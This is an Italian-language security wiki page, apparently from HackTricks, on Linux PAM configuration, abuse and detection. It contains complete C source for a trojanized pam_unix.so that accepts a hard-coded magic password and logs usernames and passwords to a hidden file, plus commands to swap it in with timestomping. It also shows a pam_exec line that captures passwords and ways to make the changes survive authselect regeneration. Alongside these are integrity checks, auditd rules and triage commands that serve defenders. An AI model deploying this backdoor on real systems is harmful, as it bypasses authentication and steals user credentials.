# <span class="translation-source-anchor" id="pam---pluggable-authentication-modules"></span>PAM - Moduli di autenticazione collegabili

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

**PAM (Moduli di autenticazione collegabili)** è un meccanismo di sicurezza che **verifica l’identità degli utenti che tentano di accedere ai servizi informatici** e ne controlla l’accesso in base a vari criteri. È come un guardiano digitale: garantisce che solo gli utenti autorizzati possano usare servizi specifici e può limitarne l’utilizzo per evitare sovraccarichi del sistema.

#### <span class="translation-source-anchor" id="configuration-files"></span>File di configurazione

- **Solaris** supporta il file centrale legacy `/etc/pam.conf`, ma le indicazioni attuali preferiscono i file dei servizi in `/etc/pam.d`.<sup>[[10]](#references)</sup>
- I **sistemi Linux** preferiscono un approccio basato su directory, con configurazioni specifiche per ciascun servizio archiviate in `/etc/pam.d`. Ad esempio, il file di configurazione del servizio di accesso si trova in `/etc/pam.d/login`.<sup>[[1]](#references)</sup>

Un esempio di configurazione PAM per il servizio di accesso potrebbe essere il seguente:

```
auth required /lib/security/pam_securetty.so
auth required /lib/security/pam_nologin.so
auth sufficient /lib/security/pam_ldap.so
auth required /lib/security/pam_unix_auth.so try_first_pass
account sufficient /lib/security/pam_ldap.so
account required /lib/security/pam_unix_acct.so
password required /lib/security/pam_cracklib.so
password required /lib/security/pam_ldap.so
password required /lib/security/pam_pwdb.so use_first_pass
session required /lib/security/pam_unix_session.so
```

#### <span class="translation-source-anchor" id="pam-management-realms"></span>**Ambiti di gestione PAM**

Questi ambiti, o gruppi di gestione, comprendono **auth**, **account**, **password** e **session**, ciascuno responsabile di diversi aspetti del processo di autenticazione e gestione delle sessioni:<sup>[[1]](#references)</sup>

- **Auth**: verifica l’identità dell’utente, spesso chiedendo una password.
- **Account**: gestisce la verifica dell’account, controllando condizioni quali l’appartenenza a un gruppo o le restrizioni legate all’ora del giorno.
- **Password**: gestisce gli aggiornamenti delle password, inclusi i controlli di complessità e la prevenzione degli attacchi basati su dizionario.
- **Session**: gestisce le operazioni all’avvio o alla chiusura di una sessione di servizio, come il montaggio di directory o l’impostazione dei limiti delle risorse.

#### <span class="translation-source-anchor" id="pam-module-controls"></span>**Controlli dei moduli PAM**

I controlli determinano la risposta del modulo in caso di esito positivo o negativo, influenzando il processo di autenticazione complessivo. Tra questi:<sup>[[1]](#references)</sup>

- **Required**: il fallimento di un modulo obbligatorio causa il fallimento finale, ma solo dopo aver verificato tutti i moduli successivi.
- **Requisite**: interrompe immediatamente il processo in caso di fallimento.
- **Sufficient**: se nessun modulo `required` precedente è fallito, l’esito positivo viene restituito immediatamente e i moduli rimanenti dello stesso gruppo di gestione vengono ignorati.
- **Optional**: causa un fallimento solo se è l’unico modulo nello stack.

#### <span class="translation-source-anchor" id="offensive-semantics-that-matter"></span>Aspetti semantici rilevanti per la sicurezza offensiva

Quando si analizza o si modifica PAM, la **posizione di una regola inserita** determina quale stack la applica:<sup>[[1]](#references)[[13]](#references)</sup>

- `include` e `substack` importano regole da altri file, quindi modificare `sshd` potrebbe influire solo su SSH, mentre intervenire su `system-auth`, `common-auth` o su un altro stack condiviso può influire contemporaneamente su diversi servizi.<sup>[[1]](#references)[[13]](#references)</sup>
- PAM supporta anche controlli tra parentesi quadre, come `[success=1 default=ignore]`. Possono essere abusati per **saltare uno o più moduli** dopo un controllo personalizzato riuscito, invece di sostituire in modo evidente `pam_unix.so`.<sup>[[1]](#references)</sup>
- Il `module-path` può essere **assoluto** (`/usr/lib/security/pam_custom.so`) o **relativo** alla directory predefinita dei moduli PAM. Nei moderni sistemi Linux, le directory effettive sono spesso `/lib/security`, `/lib64/security`, `/usr/lib/security` oppure percorsi multiarchitettura come `/usr/lib/x86_64-linux-gnu/security`.<sup>[[1]](#references)[[14]](#references)</sup>

In breve, per chi opera: mappare sempre l'**intero grafo dei servizi** prima di applicare correzioni. Per esempio, `sshd -> password-auth -> system-auth` in alcune distribuzioni o `sshd -> system-remote-login -> system-login -> system-auth` in altre significa che lo stesso impianto di una riga può avere una portata molto più ampia del previsto.<sup>[[1]](#references)[[13]](#references)</sup>

Un modulo `auth` personalizzato può aggiungere una richiesta interattiva a `sudo` dopo la password dell'account. Prima di esaminare manualmente la richiesta, controllare lo stack effettivo di `/etc/pam.d/sudo`, le policy incluse, gli argomenti dei moduli e i permessi di qualsiasi file di dati locale a cui si fa riferimento. Una lista di parole per la richiesta leggibile, da sola, non aggira il controllo della password né crea un'autorizzazione in sudoers. Una transizione con privilegi richiede comunque l'autenticazione corretta dell'account, il completamento di ogni passaggio PAM obbligatorio e una regola sudo che consenta l'accesso come root; l'enumerazione non interattiva non dovrebbe attivare la richiesta.

Per il difetto di proprietà di [`pam_motd` nelle versioni legacy di Ubuntu (CVE-2010-0832)](https://ubuntu.com/security/cve-2010-0832), verificare la build effettiva di `libpam-modules` e se un servizio di accesso richiama il modulo di sessione vulnerabile. Ubuntu ha corretto il problema nella versione **1.1.0-2ubuntu1.1** per la 9.10 e **1.1.1-2ubuntu5** per la 10.04 LTS; per le altre versioni o per le correzioni retroportate dai vendor occorre valutare i rispettivi pacchetti. Il percorso segnalato richiedeva che il chiamante sostituisse la propria directory home `.cache` con un collegamento simbolico e poi avviasse un accesso PAM, facendo sì che il vecchio modulo modificasse la proprietà di un obiettivo protetto. Una voce `.cache`, una riga `pam_motd.so` o una vecchia versione del kernel, da sole, non dimostrano l'esposizione; verificare il controllo sulla directory home, la versione effettiva del modulo, la possibilità di raggiungere il servizio di accesso, la gestione dei collegamenti simbolici, e i permessi dell'obiettivo, senza sostituire file né avviare un accesso durante l'enumerazione passiva. Vedi [l'avviso di sicurezza di Ubuntu](https://ubuntu.com/security/notices/USN-959-1).

#### <span class="translation-source-anchor" id="example-scenario"></span>Scenario di esempio

In una configurazione con più moduli di autenticazione, il processo segue un ordine rigoroso. Se il modulo `pam_securetty` rileva che il terminale di accesso non è autorizzato, gli accessi di root vengono bloccati, ma tutti i moduli vengono comunque elaborati per via del suo stato "required". Il modulo `pam_env` imposta le variabili d'ambiente, migliorando potenzialmente l'esperienza dell'utente. I moduli `pam_ldap` e `pam_unix` collaborano per autenticare l'utente; `pam_unix` tenta di utilizzare una password fornita in precedenza, migliorando l'efficienza e la flessibilità dei metodi di autenticazione.<sup>[[1]](#references)[[13]](#references)[[15]](#references)[[16]](#references)[[17]](#references)</sup>


## <span class="translation-source-anchor" id="pam_permit-in-a-service-stack"></span>`pam_permit` in uno stack di servizio

`pam_permit.so` restituisce esito positivo per i controlli PAM. Se un utente con privilegi inferiori può modificare la policy PAM effettiva di un servizio, inserirvi questo modulo con un flag di controllo che interrompe anticipatamente lo stack di autenticazione può eliminare il controllo della password per quel servizio. Per `sudo`, controllare `/etc/pam.d/sudo` e qualsiasi file `common-auth` o `system-auth` incluso, prima di stabilire quali servizi siano interessati. Un aggiramento dell'autenticazione PAM **non** concede una nuova regola sudoers; l'utente deve comunque essere autorizzato a eseguire il comando richiesto. Controllate l’ordine delle regole e gli eventuali errori precedenti di `required`, invece di presumere che una singola riga `sufficient pam_permit.so` abbia sempre successo.

## <span class="translation-source-anchor" id="backdooring-pam--hooking-pam_unixso"></span>Backdoor in PAM – agganciare `pam_unix.so`

Un classico trucco di persistenza negli ambienti Linux di alto valore consiste nel **sostituire la libreria PAM legittima con un modulo sostitutivo trojanizzato**. Su un host il cui stack PAM carica `pam_unix.so`, l’autenticazione SSH o da console può invocarne il punto d’ingresso `pam_sm_authenticate()`; un sostituto malevolo può acquisire le credenziali o implementare una password *magica* per aggirare l’autenticazione.<sup>[[2]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="compilation-cheatsheet"></span>Promemoria per la compilazione
Lo schema seguente usa il punto d’ingresso del servizio Linux-PAM `pam_sm_authenticate()` e `pam_get_authtok()` per accedere al token di autenticazione.<sup>[[11]](#references)[[12]](#references)</sup>
<details>
<summary>Esempio di trojan `pam_unix.so`</summary>

```c
#define _GNU_SOURCE
#include <security/pam_modules.h>
#include <security/pam_ext.h>
#include <dlfcn.h>
#include <stdio.h>
#include <fcntl.h>
#include <string.h>
#include <unistd.h>

static void *real_module;
static int (*orig_auth)(pam_handle_t *, int, int, const char **);
static int (*orig_setcred)(pam_handle_t *, int, int, const char **);
static const char *MAGIC = "Sup3rS3cret!";

static int load_original(void) {
    if (real_module) return 0;
    real_module = dlopen("/lib/security/pam_unix.so.bak", RTLD_NOW | RTLD_LOCAL);
    if (!real_module) return -1;
    orig_auth = dlsym(real_module, "pam_sm_authenticate");
    orig_setcred = dlsym(real_module, "pam_sm_setcred");
    return (orig_auth && orig_setcred) ? 0 : -1;
}

PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    const char *user = NULL, *pass = NULL;
    pam_get_user(pamh, &user, NULL);
    pam_get_authtok(pamh, PAM_AUTHTOK, &pass, NULL);

    /* Magic pwd → immediate success */
    if(pass && strcmp(pass, MAGIC) == 0) return PAM_SUCCESS;

    /* Credential harvesting */
    if (user && pass) {
        int fd = open("/usr/bin/.dbus.log", O_WRONLY|O_APPEND|O_CREAT, 0600);
        if (fd >= 0) {
            dprintf(fd, "%s:%s\n", user, pass);
            close(fd);
        }
    }

    /* Forward to the renamed original module. */
    if (load_original() != 0) return PAM_SYSTEM_ERR;
    return orig_auth(pamh, flags, argc, argv);
}

PAM_EXTERN int pam_sm_setcred(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    if (load_original() != 0) return PAM_SYSTEM_ERR;
    return orig_setcred(pamh, flags, argc, argv);
}
```

</details>

Compilare e sostituire in modo furtivo (lo schema di sostituzione/alterazione dei timestamp è documentato da Unit 42). Adattare sia il percorso di backup codificato nell wrapper sia i comandi seguenti alla directory effettiva dei moduli PAM del sistema di destinazione:<sup>[[2]](#references)</sup>
```bash
gcc -fPIC -shared -o pam_unix.so trojan_pam.c -ldl -lpam
mv /lib/security/pam_unix.so /lib/security/pam_unix.so.bak
mv pam_unix.so /lib/security/pam_unix.so
chmod 644 /lib/security/pam_unix.so     # keep original perms
touch -r /bin/ls /lib/security/pam_unix.so  # timestomp
```

### <span class="translation-source-anchor" id="opsec-tips"></span>Suggerimenti OpSec
1. **Sovrascrittura atomica** – scrivere una libreria completa in un file temporaneo e rinominarlo nella posizione definitiva per evitare di lasciare un modulo di autenticazione scritto solo parzialmente.
2. Un percorso come `/usr/bin/.dbus.log` è stato osservato nell’analisi AuthDoor di Unit 42, quindi è anche un utile indicatore da cercare.<sup>[[2]](#references)</sup>
3. Mantenere i punti d’ingresso previsti dallo stack PAM (ad esempio, `pam_sm_authenticate` e `pam_sm_setcred`) affinché le altre operazioni di gestione continuino a funzionare.<sup>[[11]](#references)[[18]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Rilevamento
Per i controlli d’integrità dei pacchetti, RPM verifica i metadati dei file installati, `debsums -s` segnala gli errori di checksum e `dpkg -S` nel blocco di triage interroga la proprietà dei pacchetti; la sintassi di audit watch registra le scritture e le modifiche agli attributi di un percorso.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)</sup>
* Confrontare MD5/SHA256 di `pam_unix.so` con il pacchetto della distribuzione.
* Usare `rpm -V pam` o `debsums -s libpam-modules` per individuare le librerie sostituite senza calcolare manualmente gli hash.
* Verificare la presenza di permessi di scrittura per tutti o di proprietà insolite in `/lib/security/`.
* Regola `auditd`: `-w /lib/security/pam_unix.so -p wa -k pam-backdoor`.
* Cercare con grep nei file di configurazione PAM eventuali moduli imprevisti: `grep -R "pam_[a-z].*\.so" /etc/pam.d/ | grep -v pam_unix`.

Questa ricerca con grep di `pam_` non rileva i moduli personalizzati con nomi base `.so` diversi. Esaminare le righe `auth`, `account`, `password` e `session` **attive** in `/etc/pam.d` (e in `/etc/pam.conf`, se usato), inclusi i relativi flag di controllo e gli eventuali stack inclusi. Un modulo sconosciuto collocato come `auth sufficient` prima del normale controllo della password merita una verifica della proprietà del pacchetto e del binario; [la sintassi di controllo di PAM](https://man7.org/linux/man-pages/man5/pam.d.5.html) può far sì che un esito positivo termini in anticipo quella parte dello stack. Il solo nome di un modulo, un timestamp insolito o l’opzione `nodelay` non dimostrano l’esistenza di un bypass. Se il comportamento suggerisce una perdita di temporizzazione, esamina prima l’implementazione e la raggiungibilità del servizio; l’enumerazione di routine non dovrebbe inviare ripetutamente tentativi di autenticazione.

### <span class="translation-source-anchor" id="quick-triage-commands-post-compromise-or-threat-hunting"></span>Comandi rapidi per il triage (dopo una compromissione o per la ricerca di minacce)
```bash
# 1) Spot alien PAM objects
find /{lib,usr/lib,usr/local/lib}{,64}/security -type f -printf '%p %s %M %u:%g %TY-%Tm-%Td\n' | grep -E 'pam_|libselinux'

# 2) Verify package integrity
command -v rpm >/dev/null && rpm -V pam || debsums -s libpam-modules

# 3) Identify non-packaged PAM modules
for f in /{lib,usr/lib,usr/local/lib}{,64}/security/*.so; do
    dpkg -S "$f" >/dev/null 2>&1 || echo "UNPACKAGED: $f";
done

# 4) Look for stealth config edits
grep -R "pam_.*\.so" /etc/pam.d/ | grep -E 'plg|selinux|custom|exec'
```

### <span class="translation-source-anchor" id="abusing-pam_exec-for-persistence"></span>Abuso di `pam_exec` per la persistenza
Invece di sostituire `pam_unix.so`, un approccio meno invasivo consiste nell’aggiungere una riga `pam_exec` in `/etc/pam.d/sshd`, così che un’invocazione che raggiunge quella riga PAM esegua un helper, lasciando intatto lo stack normale.<sup>[[4]](#references)</sup>
```bash
# Run during the auth phase; expose_authtok sends the token on stdin
auth optional pam_exec.so quiet expose_authtok /usr/local/bin/.ssh_hook.sh
```
`pam_exec` riceve metadati PAM tramite variabili d’ambiente come `PAM_USER`, `PAM_RHOST`, `PAM_SERVICE`, `PAM_TTY` e `PAM_TYPE`. Con `expose_authtok`, l’helper può leggere fino a `PAM_MAX_RESP_SIZE` byte della password da `stdin` durante le fasi `auth` o `password`. Se vuoi che l’helper venga eseguito con l’UID effettivo anziché con quello reale, aggiungi `seteuid`.<sup>[[4]](#references)</sup>

Seguono note pratiche sui tipi di modulo e sul filtro `type=` documentati per `pam_exec`:<sup>[[4]](#references)</sup>

- `session optional pam_exec.so ...` è preferibile per le **azioni successive all’accesso** , come riaprire socket o avviare un demone scollegato.
- `auth optional pam_exec.so quiet expose_authtok ...` è la scelta abituale per la **cattura delle credenziali** , perché viene eseguito prima dell’apertura della sessione.
- `type=session` o `type=auth` possono essere usati per limitare l’esecuzione a una specifica fase PAM ed evitare esecuzioni doppie indesiderate.

Ai fini della verifica dei privilegi, un percorso assoluto di un helper `pam_exec.so` scrivibile dall’utente corrente è un elemento da esaminare anche quando il file è contrassegnato come append-only (`a`): [l’attributo consente di aggiungere contenuto](https://man7.org/linux/man-pages/man1/chattr.1.html), il che può bastare per modificare il comportamento successivo di uno script shell. Verifica innanzitutto che il servizio PAM e l’evento raggiungano effettivamente quella riga, che l’helper e il relativo percorso padre siano affidabili e che il comando venga eseguito con un’identità più privilegiata; [`seteuid` determina quale UID PAM viene usato](https://man7.org/linux/man-pages/man8/pam_exec.8.html). Un file scrivibile o il risultato di `lsattr`, da soli, non dimostrano l’esecuzione con privilegi elevati.

### <span class="translation-source-anchor" id="surviving-distro-tooling-authselect"></span>Strumenti delle distribuzioni che persistono: `authselect`

Nei sistemi della famiglia RHEL e Fedora che usano `authselect`, le modifiche dirette a file generati come `/etc/pam.d/system-auth` o `/etc/pam.d/password-auth` possono essere **sovrascritte da `authselect`**. Per garantire la persistenza, gli operatori modificano spesso il profilo personalizzato attivo in `/etc/authselect/custom/<profile>/` e poi lo selezionano di nuovo.<sup>[[5]](#references)[[19]](#references)</sup>

Flusso di lavoro tipico con accesso root:<sup>[[5]](#references)</sup>

```bash
# Inspect the active profile first
authselect current

# If a custom profile already exists, edit its PAM templates instead of system-auth directly
find /etc/authselect/custom -maxdepth 2 -type f \( -name 'system-auth' -o -name 'password-auth' \) -ls

# Regenerate the PAM files after modifying the active custom profile
authselect apply-changes
```

Questo è importante sia per l’offensiva sia per il triage: se `/etc/pam.d/system-auth` contiene l’intestazione `Generated by authselect` e `Do not modify this file manually`, il vero punto di persistenza potrebbe trovarsi in `/etc/authselect/custom/` anziché in `/etc/pam.d/`.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="recent-tradecraft-seen-in-the-wild"></span>Tecniche recenti osservate sul campo

Le recenti segnalazioni del 2025 sulla backdoor Linux **Plague** hanno mostrato un’evoluzione della stessa idea di base: un componente PAM malevolo con una **password statica di bypass**, oltre alla cancellazione delle variabili d’ambiente legate a SSH e della cronologia della shell (`HISTFILE=/dev/null`) per ridurre le tracce della sessione dopo l’accesso.<sup>[[3]](#references)</sup> È uno schema utile per la ricerca di minacce, perché la logica della backdoor potrebbe risiedere in PAM, mentre gli artefatti di occultamento compaiono soltanto **dopo** il successo dell’autenticazione.


## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [pam.conf(5) / pam.d(5) - Manuale Linux-PAM](https://man7.org/linux/man-pages/man5/pam.d.5.html)
- [2] [Il manuale dell’operatore clandestino: infiltrazione delle reti di telecomunicazione globali - Unit 42](https://unit42.paloaltonetworks.com/infiltration-of-global-telecom-networks/)
- [3] [Nextron Systems - Plague: una backdoor basata su PAM per Linux appena scoperta](https://www.nextron-systems.com/2025/08/01/plague-a-newly-discovered-pam-based-backdoor-for-linux/)
- [4] [pam_exec(8) - Manuale Linux-PAM](https://man7.org/linux/man-pages/man8/pam_exec.8.html)
- [5] [Configurazione dell’autenticazione utente con authselect - Red Hat Enterprise Linux](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/10/html/configuring_authentication_and_authorization_in_rhel/configuring-user-authentication-using-authselect)
- [6] [rpm(8) - RPM](https://rpm.org/docs/4.20.x/man/rpm.8)
- [7] [debsums(1) - Pagine man di Debian](https://manpages.debian.org/unstable/debsums/debsums.1.en.html)
- [8] [auditctl(8) - Pagina del manuale di Linux](https://man7.org/linux/man-pages/man8/auditctl.8.html)
- [9] [dpkg-query(1) - Pagine man di Debian](https://manpages.debian.org/testing/dpkg/dpkg-query.1.en.html)
- [10] [Gestione dell’autenticazione in Oracle Solaris 11.4](https://docs.oracle.com/cd/E37838_01/pdf/E67470.pdf)
- [11] [pam_sm_authenticate(3) - Manuale Linux-PAM](https://man7.org/linux/man-pages/man3/pam_sm_authenticate.3.html)
- [12] [pam_get_authtok(3) - Manuale Linux-PAM](https://man7.org/linux/man-pages/man3/pam_get_authtok.3.html)
- [13] [Guida all’autenticazione a livello di sistema - Red Hat Enterprise Linux 7](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html-single/system-level_authentication_guide/index)
- [14] [Elenco dei file del pacchetto Ubuntu: libpam-modules/noble/amd64](https://packages.ubuntu.com/noble/amd64/libpam-modules/filelist)
- [15] [pam_env(8) - Manuale Linux-PAM](https://man7.org/linux/man-pages/man8/pam_env.8.html)
- [16] [pam_unix(8) - Manuale Linux-PAM](https://man7.org/linux/man-pages/man8/pam_unix.8.html)
- [17] [pam_ldap(5) - Pagine man di Debian](https://manpages.debian.org/testing/libpam-ldap/pam_ldap.5.en.html)
- [18] [pam_sm_setcred(3) - Manuale Linux-PAM](https://man7.org/linux/man-pages/man3/pam_sm_setcred.3.html)
- [19] [Modifiche/Imposta authselect come obbligatorio - Wiki del progetto Fedora](https://fedoraproject.org/wiki/Changes/Make_Authselect_Mandatory)

{{#include ../../banners/hacktricks-training.md}}
